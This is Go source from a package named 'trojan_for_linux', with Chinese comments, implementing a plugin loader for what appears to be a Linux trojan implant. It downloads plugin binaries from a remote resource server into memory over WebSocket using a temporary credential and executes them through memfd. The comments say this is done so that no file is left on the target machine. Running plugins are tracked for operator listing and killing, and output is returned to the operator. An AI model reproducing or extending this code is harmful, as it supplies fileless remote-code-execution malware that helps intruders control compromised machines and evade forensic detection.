package core

import (
	"context"
	"fmt"
	"strings"

	"trojan_for_linux/config"
	"trojan_for_linux/tools"
)

const maxPluginObjectSize = 16 << 20

// DownPluginBytes 把 plugin 分区的对象拉进内存，不落盘。
// server 是资源中心地址（空则用编译期默认值），credential 是临时拉取凭据。
//
// 插件固定走 WebSocket 数据面（RAPI[1]），帧协议与文件收发同一套。
func DownPluginBytes(server, credential string) ([]byte, error) {
	client, err := newFSClient(fsTransportWS, resourceAddr(server), config.RAPI[1])
	if err != nil {
		return nil, fmt.Errorf("连接文件节点失败: %v", err)
	}
	defer client.close()

	// 凭据握手：凭据即握手首帧的加密密钥，文件节点命中后签发一次性会话密钥。
	if err := client.handshake(credential, tools.FSOpPull); err != nil {
		return nil, err
	}

	total := client.totalSize()
	if total <= 0 || total > maxPluginObjectSize {
		return nil, fmt.Errorf("插件对象大小非法或超过 %d 字节上限", maxPluginObjectSize)
	}
	out := make([]byte, total)
	var received int64
	err = client.pullStream(total, func(offset int64, data []byte) error {
		if offset+int64(len(data)) > total {
			return fmt.Errorf("插件分片越界")
		}
		copy(out[offset:], data)
		received += int64(len(data))
		return nil
	})
	if err != nil {
		return nil, err
	}
	if received != total {
		return nil, fmt.Errorf("插件分片不完整")
	}
	return out, nil
}

// 插件加载器
//
// 任务内容格式（由服务中心按资源中心选择拼好）：
//
//	资源中心地址|临时拉取凭据|文件类型|执行方式|参数
//
// 参数放最后，允许包含分隔符。插件对象只进内存，经 memfd 承载后由子进程执行，
// 不在目标机文件系统留下任何文件。
func LoadPlugin(newkey string, task_type string, task_time int64, contents string) {
	parts := strings.SplitN(contents, "|", 5)
	if len(parts) < 5 {
		TaskRetInfo(newkey, "插件任务参数错误", task_time)
		return
	}
	server, credential, filetype, executor, param := parts[0], parts[1], parts[2], parts[3], parts[4]

	if filetype == "bof" {
		TaskRetInfo(newkey, "当前平台不支持 BOF 插件（仅支持 Windows x64）", task_time)
		return
	}
	if executor == "shellcode" {
		TaskRetInfo(newkey, "该插件执行方式已不再支持（新架构下编译只在端点侧进行）", task_time)
		return
	}

	object, err := DownPluginBytes(server, credential)
	if err != nil {
		TaskRetInfo(newkey, "插件下载失败："+err.Error(), task_time)
		return
	}
	// 架构校验以插件真实字节为准：声明可以写错，也可以不写。
	if err := checkPluginArch(object); err != nil {
		TaskRetInfo(newkey, "插件架构校验失败："+err.Error(), task_time)
		return
	}
	f, err := memfdLoad(memfdName, object)
	if err != nil {
		TaskRetInfo(newkey, "插件内存加载失败："+err.Error()+"（目标内核可能启用了 vm.memfd_noexec 或未挂载 /proc）", task_time)
		return
	}

	// 运行中插件登记（0xAB）：编号用于 list/kill，任务结束注销。
	// 插件不设固定执行上限，生命周期由操作员经 0xAB kill 治理。
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	run := registerPlugin(filetype, executor, func() bool { cancel(); return true })
	defer unregisterPlugin(run.id)

	text := runMemfdCtx(f, executor, param, ctx, run)
	if strings.TrimSpace(text) == "" {
		text = "插件执行完成（无输出）"
	}
	TaskRetInfo(newkey, text+pluginIDNote(run.id), task_time)
}
